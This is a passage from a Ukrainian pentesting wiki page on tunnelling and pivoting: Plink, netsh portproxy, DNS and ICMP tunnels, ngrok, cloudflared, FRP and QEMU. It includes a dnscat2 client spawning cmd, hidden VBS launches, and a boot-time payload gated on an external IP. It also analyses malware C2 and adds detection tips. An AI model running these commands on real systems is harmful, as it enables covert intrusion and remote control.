Plink — це засіб командного рядка PuTTY для підключення з параметрами переспрямування SSH, подібними до `ssh`.<sup>[[22]](#references)</sup>

Для порту SSH використовуйте велику літеру `-P`. Параметр `-pw` збережено для сумісності, але він показує пароль у списку процесів; за можливості надавайте перевагу автентифікації за ключем або параметру `-pwfile`.<sup>[[22]](#references)[[23]](#references)</sup>

Оскільки цей виконуваний файл запускатиметься на цільовій системі й є клієнтом SSH, відкрийте службу SSH і порт для зворотного підключення; у наведеному нижче прикладі використовується `-R` для переспрямування локально доступного порту на машину зловмисника.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## Windows netsh

### Port2Port

Під час створення або зміни постійних правил `portproxy` використовуйте контекст із необхідними для хоста дозволами. У документації Microsoft описано форми додавання, перегляду й видалення `v4tov4`, які наведено нижче.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>Розгортання `portproxy` через заплановане завдання

Якщо є облікові дані адміністратора, віддалений запуск через Планувальник завдань дає змогу встановити вбудоване правило переспрямування без завантаження спеціальної програми ретрансляції. Наприклад, [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md) може налаштувати прослуховування pivot-вузла на TCP/443 і переспрямування з’єднання до внутрішньої служби SMB.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

Правило є постійним, тому перегляньте його за допомогою `netsh interface portproxy show v4tov4` і явно видаліть після тестування. Пам’ятайте, що `portproxy` забезпечує лише переспрямування; брандмауер хоста також має дозволяти порт прослуховування.<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>Маскування порту з фільтрацією за джерелом за допомогою WinDivert

Маючи права адміністратора для завантаження драйвера пакетів, імплант для Windows може залишати слухач на високому локальному порту, водночас представляючи вибраному контролеру порт наявної служби. У описаній реалізації WinDivert вхідний фільтр перевіряв **і** публічний порт призначення TCP, і налаштовану IP-адресу джерела, змінював адресу призначення на локальний порт слухача бекдора, а порт джерела вихідних пакетів — на публічний порт служби. На відміну від `netsh portproxy` або загального [перенаправлення PortBender](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), цей фільтр залишає публічний порт доступним для легітимної служби з інших IP-адрес джерела.<sup>[[68]](#references)</sup>

Імплант перевіряв перенаправлені підключення на наявність `0x11223344`; лише відповідні сесії переходили до обробки команд. Він переспрямовував сесії, які не відповідали умовам, до справжньої служби на `127.0.0.1:<external_port>`, тож хибний тригер не обов’язково виведе службу з ладу. Для цього підходу потрібні драйвер, внутрішній слухач, фільтрація джерела, **двонапрямне** переписування портів і робочий резервний шлях; переписування лише вхідних пакетів не зберегло б очікуваний зовнішній порт у відповідях.<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDP і Proxifier

Потрібен **доступ до системи через RDP**.\
Завантажити:

SocksOverRDP використовує динамічні віртуальні канали Remote Desktop для передавання з’єднання SOCKS5 через наявний сеанс RDP; клієнтський плагін прослуховує `127.0.0.1:1080`, а серверний компонент запускається на цільовому вузлі RDP.<sup>[[25]](#references)</sup>

1. [Двійкові файли SocksOverRDP x64](https://github.com/nccgroup/SocksOverRDP/releases) — цей інструмент використовує `Dynamic Virtual Channels` (`DVC`) із функції Windows «Служба віддалених робочих столів». DVC відповідають за **тунелювання пакетів через з’єднання RDP**.
2. [Портативний двійковий файл Proxifier](https://www.proxifier.com/download/#win-tab)

На клієнтському комп’ютері завантажте **`SocksOverRDP-Plugin.dll`** ось так:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

Тепер ми можемо **підключитися** до **цілі** через **RDP** за допомогою **`mstsc.exe`**, і має з’явитися **запит** із повідомленням, що **плагін SocksOverRDP увімкнено** і він **прослуховуватиме** порт **127.0.0.1:1080**.

**Підключіться** через **RDP** і завантажте та запустіть на машині цілі виконуваний файл `SocksOverRDP-Server.exe`:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

Тепер перевірте на своїй машині (атакувальника), що порт 1080 прослуховується:

```
netstat -antb | findstr 1080
```

Тепер можна скористатися [**Proxifier**](https://www.proxifier.com/), щоб спрямовувати трафік через цей порт.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>Пошук віртуальних каналів RDP

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) — це ще один тунель через віртуальний канал RDP; його стандартна назва каналу — `rdp2tcp`, хоча оператор може вибрати іншу назву.<sup>[[56]](#references)</sup> Створення та закриття каналів фіксуються в `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` як події з ідентифікаторами **132** і **148**. Шукайте `rdp2tcp` і рідкісні або випадкові назви каналів, а потім порівнюйте їх з очікуваними каналами, як-от `XPSRD`, `cliprdr` та `Microsoft::Windows::RDS::DisplayControl`.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Проксування графічних програм Windows

За допомогою [**Proxifier**](https://www.proxifier.com/) можна налаштувати графічні програми Windows для роботи через проксі.<sup>[[26]](#references)</sup>\
У розділі **Profile -> Proxy Servers** додайте IP-адресу та порт SOCKS-сервера.\
У розділі **Profile -> Proxification Rules** додайте назву програми, яку потрібно проксувати, і з’єднання з IP-адресами, для яких потрібно використовувати проксі; правила Proxifier можуть враховувати програми, цільові вузли та порти.<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>Тунелювання через NTLM-проксі

Згаданий раніше інструмент **Rpivot** може пересилати трафік через проксі з автентифікацією NTLM. **OpenVPN** також може маршрутизувати трафік через такий проксі, якщо налаштувати файл автентифікації та метод NTLMv2; це проходження через проксі, а не обхід автентифікації проксі.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm автентифікується на висхідних NTLM-проксі, відкриває локальні порти прослуховування та може зіставити локальний порт тунелю з цільовою службою; клієнти можуть використовувати цей локальний порт.<sup>[[29]](#references)</sup>\
Наприклад, для переадресації порту 443

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

Тепер, якщо, наприклад, налаштувати службу **SSH** на машині цілі на прослуховування порту 443, до неї можна підключитися через порт 2222 на машині атакувальника.<sup>[[29]](#references)</sup>\
Також можна використати **meterpreter** , який підключається до localhost:443, поки атакувальник прослуховує порт 2222.<sup>[[29]](#references)</sup>

## YARP

YARP (Yet Another Reverse Proxy) — це набір інструментів Microsoft для створення зворотного проксі на .NET. Його можна знайти тут: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>DNS-тунелювання

### <span class="translation-source-anchor" id="iodine"></span>Йод

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine створює тунель IPv4 через DNS-запити та використовує інтерфейси TUN; згідно з документацією, для налаштування на обох кінцях потрібні права, необхідні для створення таких інтерфейсів.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

Передавання даних через DNS створює більше накладних витрат, ніж пряме TCP-з’єднання, і зазвичай працює повільно; через цей тунель можна створити стиснене SSH-з’єднання за допомогою:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**Завантажити звідси**](https://github.com/iagox86/dnscat2).

Dnscat2 встановлює зашифрований канал керування через DNS; наведені нижче команди сервера та клієнта відповідають задокументованому використанню.<sup>[[32]](#references)</sup>

Якщо натомість у вас є запис **ексфільтрації незашифрованим DNSCat**, див. [Декодування PCAP DNSCat і відновлення потоку](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md). Цей криміналістичний процес має інші передумови, ніж налаштування зашифрованого тунелю.

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### <span class="translation-source-anchor" id="in-powershell"></span>**У PowerShell**

За допомогою [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) можна запустити клієнт dnscat2 у PowerShell; у файлі README описано параметри `Start-Dnscat2`, наведені нижче.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**Перенаправлення портів за допомогою dnscat**

Інтерактивна команда `listen` у Dnscat2 прив’язує локальний прослуховувач до віддаленого хоста й порту.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>Зміна DNS у Proxychains

Proxychains-ng перехоплює динамічно скомпоновані TCP-з’єднання й не може передавати UDP або ICMP; проксіювання DNS налаштовується, тож перевірте встановлений файл `proxychains.conf` і допоміжний засіб резолвера, а не припускайте, що використовується фіксований публічний резолвер. Старі скрипти `proxyresolv` надають змінну `PROXY_DNS_SERVER` для вибору резолвера; якщо потрібні внутрішні імена, використовуйте резолвер, доступний із проміжного вузла.<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Тунелі на Go

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>Власний C2 через DNS TXT / HTTP JSON (AK47C2)

Актор Storm-2603 створив **двоканальний C2 («AK47C2»)** , який зловживає *лише* вихідним трафіком **DNS** і **звичайними HTTP POST-запитами** — двома протоколами, які корпоративні мережі рідко блокують.<sup>[[2]](#references)</sup>

1. **Режим DNS (AK47DNS)**
   • Генерує випадковий 5-символьний SessionID (наприклад, `H4T14`).  
   • Додає на початок `1` для *запитів завдань* або `2` для *результатів* і об’єднує різні поля (прапорці, SessionID, ім’я комп’ютера).  
   • Кожне поле **шифрується XOR із ключем ASCII `VHBD@H`**, кодується у шістнадцятковому форматі, а поля з’єднуються крапками; наприкінці додається домен, контрольований зловмисником:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • Для запитів використовуються `DnsQuery()` для записів **TXT** (а також резервних записів **MG**).  
   • Якщо розмір відповіді перевищує 0xFF байтів, бекдор **розбиває** дані на фрагменти по 63 байти та вставляє маркери:
     `s<SessionID>t<TOTAL>p<POS>` щоб сервер C2 міг відновити їхній порядок.

2. **Режим HTTP (AK47HTTP)**
   • Формує JSON-об’єкт:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • Увесь блок даних XOR-шифрується ключем `VHBD@H` → перетворюється на шістнадцятковий формат → надсилається в тілі **`POST /`** із заголовком `Content-Type: text/plain`.
   • Відповідь кодується так само, а поле `cmd` виконується за допомогою `cmd.exe /c <command> 2>&1`.

Нотатки для синьої команди
• Шукайте незвичні **TXT-запити** , у яких перша мітка містить довгу шістнадцяткову послідовність і запити завжди надсилаються до одного рідкісного домену.  
• Сталий ключ XOR, за яким іде ASCII-шістнадцяткове кодування, легко виявити за допомогою YARA: `6?56484244?484` (`VHBD@H` у шістнадцятковому форматі).  
• Для HTTP позначайте POST-запити з типом вмісту text/plain, тіла яких складаються лише із шістнадцяткових символів і мають парну кількість байтів.

{{#note}}
Канал обмежує довжину кожної піддоменної мітки лімітом DNS у 63 октети, але сама лише відповідність протоколу не робить його непомітним; рідкісні домени, довгі шістнадцяткові мітки та великий обсяг запитів залишаються ознаками для виявлення.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>Тунелювання ICMP

### <span class="translation-source-anchor" id="hans"></span>Ганс

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

У документації Hans описано тунель IPv4 через ICMP із використанням пристрою TUN і запитів ICMP Echo; для налаштування потрібні права, достатні для створення інтерфейсу.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**Завантажити звідси**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng передає TCP-з’єднання через ICMP і використовує наведені нижче параметри `-p`, `-l`, `-r` і `-R` для проксі, локального прослуховувача, вузла призначення та порту призначення відповідно.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/) — це агент для публікації локальних мережевих служб в Інтернеті через захищений тунель; у документації CLI описано кінцеві точки HTTP, TCP і URL для файлів, а ім’я хоста надрукованої кінцевої точки може відрізнятися залежно від кінцевої точки й облікового запису.<sup>[[39]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>Встановлення

- Створіть обліковий запис: https://ngrok.com/signup
- Завантаження клієнта:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>Основні способи використання

**Документація:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_За потреби агент також підтримує параметри автентифікації та TLS.<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>Тунелювання TCP

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>Публікація файлів через HTTP

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>Перехоплення HTTP-запитів

_Корисно для XSS, SSRF, SSTI тощо..._\
За замовчуванням автономний агент надає інтерфейс перевірки HTTP за адресою `http://127.0.0.1:4040`; цей інтерфейс призначений для HTTP-трафіку.<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>Тунелювання внутрішньої HTTP-служби

Параметр `--host-header=rewrite` переписує заголовок HTTP `Host` для upstream-вузла, щоб він відповідав локальній службі.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>Приклад простої конфігурації ngrok.yaml

Тут використовується конфігурація ngrok Agent Config v2; у названих тунелях застосовуються параметри `proto` та `addr`, а запускаються вони командою `ngrok start`.<sup>[[42]](#references)</sup> Відкривається 3 тунелі:

- 2 TCP
- 1 HTTP зі статичними файлами, розміщеними з /tmp/httpbin/

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Тунелі розробника Microsoft

Microsoft Dev Tunnels може публікувати локальну службу на основі TCP через інфраструктуру ретрансляції Microsoft. CLI хоста створює вихідний тунель, а `devtunnel connect` відтворює розміщений порт на клієнті; за замовчуванням для тунелів потрібна автентифікація, якщо тільки засоби контролю доступу навмисно не послаблено.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

Це може відкрити доступ до RDP через `*.devtunnels.ms`, не відкриваючи нового вхідного порту на периметрі. Також це можна поєднати з тунелем через віртуальний канал RDP, наприклад `rdp2tcp`, перетворивши сеанс RDP на проміжний вузол для подальшого переспрямування довільного TCP-трафіку.<sup>[[58]](#references)</sup>

Під час пошуку загроз зіставляйте запуск CLI Dev Tunnels із DNS/TLS-трафіком до `*.devtunnels.ms` та неочікуваними подіями віртуального каналу RDP. Автентифікований тунель не є безпечним лише тому, що використовує ретранслятор, який належить Microsoft.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared (тунель Cloudflare)

Конектор `cloudflared` у Cloudflare Tunnel встановлює вихідні з’єднання; опубліковані застосунки можуть маршрутизувати HTTP, HTTPS, TCP, SSH і RDP, тоді як швидкі тунелі призначені для розробки HTTP-застосунків.<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>Однорядкова команда для швидкого тунелю

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>Джерело SOCKS5 (застарілий режим)

Застарілий прапорець `--socks5` вказує `cloudflared`, що локальне джерело використовує SOCKS5; він не створює локальний слухач SOCKS5. Для керованого тунелю параметр `originRequest.proxyType: socks` налаштовує роботу з джерелом SOCKS5.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>Постійні тунелі з DNS

У конфігурації тунелю, що керується локально, використовуються наведені нижче ключі в нижньому регістрі: `tunnel`, `credentials-file` і `url`.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

Запустіть конектор:

```bash
cloudflared tunnel run mytunnel
```

Конектор встановлює вихідні з’єднання та за замовчуванням узгоджує QUIC із переходом на HTTP/2 у разі потреби; не слід вважати, що кожне розгортання використовує TCP/443. Запускайте його лише з привілеями, необхідними для вашого розгортання.<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP (швидкий зворотний проксі-сервер)

[`frp`](https://github.com/fatedier/frp) — це зворотний проксі на Go, що підтримує **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX і XTCP**. XTCP використовує P2P-пробивання NAT, успіх якого залежить від NAT. Починаючи з **v0.53.0** , він може працювати як **шлюз SSH-тунелю**, тож цільовий хост може використовувати стандартний клієнт OpenSSH без бінарного файла `frpc`.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>Класичний зворотний TCP-тунель

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>Використання нового шлюзу SSH (без бінарного файла frpc)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

Наведена вище команда публікує порт **8080** жертви як **attacker_ip:9000** за допомогою стандартного клієнта OpenSSH, а `frps` забезпечує роботу шлюзу.<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>Зворотні UDP-з’єднання за допомогою STUN

Запити STUN Binding, надіслані через UDP-сокет, можуть розкрити його зовнішню IP-адресу й порт, а періодичний трафік підтримує активність прив’язки NAT. Публічний STUN-сервер не є ретранслятором довільних керувальних пакетів.<sup>[[60]](#references)</sup> В одному з проаналізованих рішень для зворотного з’єднання той самий UDP-сокет використовувався для короткої керувальної дейтаграми, після чого для отримання та виконання команд після надходження сигналу використовувалося *окреме вихідне TCP-з’єднання* .<sup>[[59]](#references)</sup>

Щоб отримати UDP-пакет від контролера, у такій схемі все одно потрібно надати контролеру дані про відображення та відповідати політиці фільтрації NAT. Фільтрація, залежна від адреси або порту, може приймати відповіді від STUN-сервера, але відкидати пакети з іншої кінцевої точки.<sup>[[60]](#references)[[61]](#references)</sup> Шлях встановлення зв’язку проаналізованого бекдора не було перевірено, тому самі лише успішні відповіді STUN не доводять, що його канал керування доступний.<sup>[[59]](#references)</sup> Інший протокол із явним встановленням зв’язку та резервним ретранслятором описано в розділі див. [Обхід NAT для камер PPPP](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport).

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>Приховані тунелі на базі віртуальних машин із QEMU

Мережа QEMU у користувацькому режимі не потребує прав root або адміністратора для віртуальної мережі, а `-netdev user,hostfwd=...` перенаправляє TCP-, UDP- або UNIX-з’єднання з хоста до гостьової системи.<sup>[[51]](#references)</sup> TrustedSec задокументувала віртуальну машину QEMU з Tiny Core і спробу зворотного SSH-тунелю під час інциденту, у якому EDR, орієнтована на хост, могла не помітити активність усередині гостьової системи.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>Коротка команда в один рядок

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• Наведена вище команда запускає гостьову систему **Tiny Core Linux** з 256 МіБ пам’яті та образом диска qcow2; цей образ не є диском у оперативній пам’яті.
• Порт **2222/tcp** на хості Windows прозоро перенаправляється на **22/tcp** усередині гостьової системи.  
• З погляду зловмисника ціль просто відкриває порт 2222; будь-які пакети, що надходять на нього, обробляє SSH-сервер, запущений у віртуальній машині.

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>Прихований запуск через VBScript

TrustedSec спостерігала запуски QEMU, керовані VBS, і образи Tiny Core в описаному вище інциденті.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

Запуск скрипту за допомогою `cscript.exe //B update.vbs` приховує вікно.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>Закріплення у гостьовій системі

В описаному інциденті йдеться про закріплення у гостьовій системі Tiny Core без збереження стану за допомогою `/opt/bootlocal.sh` і `/opt/filetool.lst`:<sup>[[1]](#references)</sup>

1. Розмістіть корисне навантаження у `/opt/123.out`  
2. Додайте до `/opt/bootlocal.sh`:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. Додайте `home/tc` і `opt` до `/opt/filetool.lst`, щоб під час завершення роботи корисне навантаження було запаковано в `mydata.tgz`.

### <span class="translation-source-anchor" id="telemetry-considerations"></span>Міркування щодо телеметрії

• На хості все ще видно процес QEMU, образ qcow2 і будь-який перенаправлений із хоста порт для прослуховування.
• Сканування процесів лише на хості може не перевіряти процеси гостьової системи, але віртуалізація не гарантує уникнення виявлення: мережева телеметрія, телеметрія QEMU та образів усе одно може викрити це.<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>Поради для захисників

• Сповіщайте про **неочікувані виконувані файли QEMU/VirtualBox/KVM** у шляхах, доступних для запису користувачам.  
• Блокуйте вихідні з’єднання, що ініціюються з `qemu-system*.exe`.  
• Шукайте рідкісні порти для прослуховування (2222, 10022, …), що починають прослуховуватися відразу після запуску QEMU.

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>Вузли ретрансляції IIS/HTTP.sys через `HttpAddUrl` (ShadowPad)

У Check Point описують модуль ShadowPad для IIS як засіб перетворення скомпрометованих периферійних вебсерверів на вузли бекдору й ретрансляції шляхом прив’язування префіксів URL через `HttpAddUrl`.<sup>[[3]](#references)</sup>

У тому самому звіті докладно описано стандартні параметри, прослуховувачі з масками, розшифрування пакетів, черги ретрансляції та телеметрію налагодження, зведені нижче.<sup>[[3]](#references)</sup>

* **Стандартні параметри конфігурації** — якщо в JSON-конфігурації модуля не вказано значення, використовуються правдоподібні стандартні параметри IIS (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`). Завдяки цьому IIS відповідає на звичайний трафік із відповідним брендуванням.
* **Перехоплення за маскою** — оператори задають список префіксів URL, розділених крапками з комою (маски в імені хоста й шляху). Модуль викликає `HttpAddUrl` для кожного запису, тому HTTP.sys спрямовує відповідні запити до шкідливого обробника; запити, що не відповідають масці, обробляються звичайним механізмом IIS.
* **Зашифрований перший пакет** — перші два байти тіла запиту містять початкове значення для власного 32-бітного генератора псевдовипадкових чисел. Перед розбором протоколу кожен наступний байт проходить операцію XOR із згенерованою гамою:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Оркестрація ретрансляції** — модуль підтримує два списки: «сервери» (вузли вище за течією) і «клієнти» (імпланти нижче за течією). Записи видаляються, якщо протягом приблизно 30 секунд не надходить сигнал перевірки зв’язку. Коли обидва списки непорожні, модуль з’єднує перший працездатний сервер із першим працездатним клієнтом і просто передає байти між їхніми сокетами, доки одна зі сторін не закриє з’єднання.
* **Телеметрія налагодження** — за бажанням журналювання фіксує IP-адреси джерела й призначення, а також загальний обсяг пересланих байтів для кожної пари. Дослідники використали ці зачіпки, щоб відтворити мережу ShadowPad, що охоплювала кількох жертв.

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>Інші матеріали для ознайомлення

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Приховуючись у тінях: приховані тунелі за допомогою віртуалізації QEMU](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research — До ToolShell: дослідження попередніх операцій Storm-2603 із використанням програм-вимагачів](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research — Усередині Ink Dragon: розкриття ретрансляційної мережі та внутрішньої будови прихованої наступальної операції](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [README Evil-WinRM](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Довідник Nmap: обхід обмежень брандмауера/IDS](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [Посібник OpenBSD ssh](https://man.openbsd.org/ssh)
